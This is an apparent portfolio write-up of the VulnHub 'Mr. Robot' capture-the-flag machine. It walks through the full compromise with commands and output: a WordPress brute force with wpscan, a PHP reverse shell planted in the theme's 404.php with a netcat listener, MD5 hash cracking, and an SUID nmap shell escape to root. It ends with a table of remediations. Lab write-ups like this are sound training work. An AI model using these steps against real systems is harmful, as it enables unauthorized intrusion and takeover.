# 🤖 Mr. Robot — VulnHub Writeup

> **Full root compromise** via WordPress credential brute force → PHP reverse shell → SUID nmap privilege escalation.  
> Platform: VulnHub · Difficulty: Intermediate · OS: Linux (Ubuntu)

---

## 📋 Machine Summary

| Field | Detail |
|---|---|
| **Machine** | Mr. Robot |
| **Platform** | VulnHub |
| **Target IP** | 192.168.56.104 |
| **Attacker** | Kali Linux (192.168.56.1) |
| **Keys** | 3 / 3 captured ✅ |
| **Root** | ✅ Achieved |
| **Theme** | Mr. Robot / fsociety CTF |

---

## 🗺️ Attack Chain

```
[Port Scan]           nmap → HTTP(80), HTTPS(443) on Apache; SSH closed
       ↓
[Web Enum]            Landing page: fsociety-themed terminal
       ↓
[robots.txt]          Exposes fsocity.dic (wordlist) + /key-1-of-3.txt → Key 1 ✓
       ↓
[Dir Enum]            gobuster → /wp-login, /wp-admin, WordPress confirmed
       ↓
[Brute Force]         wpscan -U/-P fsocity.dic → Elliot / ER28-0652
       ↓
[WP Admin Access]     WordPress 4.3.1 dashboard (Twenty Fifteen theme)
       ↓
[RCE]                 PHP reverse shell injected into 404.php via Theme Editor
       ↓
[Initial Shell]       nc -nvlp 7878 → shell as daemon
       ↓
[Lateral Movement]    /home/robot/password.raw-md5 → CrackStation → abcdefghijklmnopqrstuvwxyz
       ↓
[su robot]            Key 2 retrieved ✓
       ↓
[SUID nmap]           find / -perm -u=s → /usr/local/bin/nmap (SUID)
       ↓
[PrivEsc]             nmap --interactive → !/bin/sh → root
       ↓
[Root ✅]             cat /root/key-3-of-3.txt → Key 3 ✓
```

---

## 🔍 Reconnaissance

### Nmap
```bash
sudo nmap -Pn -sV -sC -T5 -p- 192.168.56.104
```

**Open Ports:**
| Port | Service | Detail |
|---|---|---|
| 22/tcp | SSH | **Closed** |
| 80/tcp | HTTP | Apache httpd — custom landing page |
| 443/tcp | HTTPS | Apache httpd — self-signed cert (expired) |

### robots.txt
Browsing to `/robots` revealed two critical entries:

```
User-agent: *
fsocity.dic        ← custom dictionary file (858,160 words)
key-1-of-3.txt     ← Key 1 directly accessible
```

> **Key 1** retrieved from `http://192.168.56.104/key-1-of-3.txt` — no authentication required.

### Directory Enumeration
```bash
gobuster dir -u http://192.168.56.104 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```
Confirmed: `/wp-login`, `/wp-admin`, `/wp-content`, `/wp-includes` — full WordPress installation.

---

## 💥 Exploitation — WPScan Brute Force + PHP Reverse Shell

### Step 1 — Brute Force WordPress with fsocity.dic
```bash
wpscan --url http://192.168.56.104/wp-login.php -U robot/fsocity.dic -P robot/fsocity.dic
```
**Result:** `Username: Elliot, Password: ER28-0652`

### Step 2 — Login & Inject Reverse Shell
1. Login to `/wp-admin` as `Elliot`
2. Navigate to **Appearance > Editor > 404 Template (404.php)**
3. Replace content with PHP reverse shell (LHOST: 192.168.56.1, LPORT: 7878)
4. Save and trigger by visiting a non-existent page

### Step 3 — Catch the Shell
```bash
nc -nvlp 7878
# connect to [192.168.56.1] from [192.168.56.104]:52993
# uid=1(daemon) gid=1(daemon)
```

---

## 🔑 Lateral Movement — robot User

### Find the MD5 hash
```bash
cd /home/robot
cat password.raw-md5
# robot:c3fcd3d76192e4007dfb496cca67e13b
```

### Crack the hash
Submitted to [CrackStation](https://crackstation.net):

| Hash | Type | Result |
|---|---|---|
| `c3fcd3d76192e4007dfb496cca67e13b` | MD5 | `abcdefghijklmnopqrstuvwxyz` |

### Switch user
```bash
su robot
# Password: abcdefghijklmnopqrstuvwxyz
cat key-2-of-3.txt   # Key 2 ✓
```

---

## ⬆️ Privilege Escalation — SUID nmap Interactive Mode

### Enumerate SUID binaries
```bash
find / -perm -u=s 2>/dev/null
# /usr/local/bin/nmap   ← exploitable (v3.81 — has --interactive mode)
```

### Escalate
```bash
nmap --interactive
nmap> !/bin/sh
# whoami
# root
```

> nmap v3.81 supports `--interactive` mode which allows shell commands with `!`. Since nmap has the SUID bit set, the spawned shell inherits root privileges.

---

## 🏁 Keys Captured

| Key | Location | Method |
|---|---|---|
| Key 1 | `/key-1-of-3.txt` | Directly accessible via robots.txt disclosure |
| Key 2 | `/home/robot/key-2-of-3.txt` | After cracking MD5 hash and `su robot` |
| Key 3 | `/root/key-3-of-3.txt` | After root shell via SUID nmap |

---

## 🛡️ Key Vulnerabilities

| # | Finding | Severity | Fix |
|---|---|---|---|
| 1 | WordPress credential brute force | 🔴 Critical | Rate limiting, MFA, strong passwords |
| 2 | PHP RCE via WordPress Theme Editor | 🔴 Critical | `define('DISALLOW_FILE_EDIT', true)` in wp-config.php |
| 3 | SUID nmap binary | 🟠 High | `chmod u-s /usr/local/bin/nmap`; upgrade nmap |
| 4 | MD5 password stored in world-readable file | 🟠 High | Use bcrypt/Argon2; restrict file permissions |
| 5 | Wordlist exposed in robots.txt | 🟡 Medium | Never list sensitive files in robots.txt |
| 6 | WordPress version disclosure | 🟢 Low | Keep WordPress updated; suppress version meta |

---

## 🧰 Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning & service fingerprinting |
| `gobuster` | Web directory enumeration |
| `WPScan` | WordPress enumeration & brute force |
| `netcat` | Reverse shell listener |
| `CrackStation` | Online MD5 hash cracking |
| `nmap --interactive` | SUID shell escape (on target) |

---

## 📄 Full Report

A professional-grade vulnerability assessment report (`.docx`) is included in this repository with all 20 screenshots, detailed findings, and remediation recommendations.

---

*Writeup by [Primenexuss](https://github.com/PrimeNexuss) — Nex-Experience Homelab Portfolio*
